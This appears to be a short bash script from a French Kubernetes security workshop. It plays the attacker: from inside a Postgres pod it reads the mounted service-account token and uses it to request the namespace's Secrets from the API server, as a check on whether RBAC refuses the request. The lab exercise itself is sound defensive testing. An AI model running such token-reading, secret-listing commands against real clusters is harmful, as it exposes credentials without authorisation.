#!/usr/bin/env bash
# Atelier 10 — Joue l'attaquant : DEPUIS le pod campus-postgres, demande à l'API server
# la liste des Secrets du namespace campus, avec le jeton du compte de service monté dans le pod.
# Usage : bash scripts/lire-secrets-depuis-pod.sh
# Refusé : « 403 Forbidden ». Autorisé : le début de la liste des Secrets (300 caractères).

kubectl -n campus exec deploy/campus-postgres -- sh -c \
  'wget -qO- --no-check-certificate --header "Authorization: Bearer $(cat /var/run/secrets/kubernetes.io/serviceaccount/token)" https://kubernetes.default.svc/api/v1/namespaces/campus/secrets' \
  | head -c 300
echo
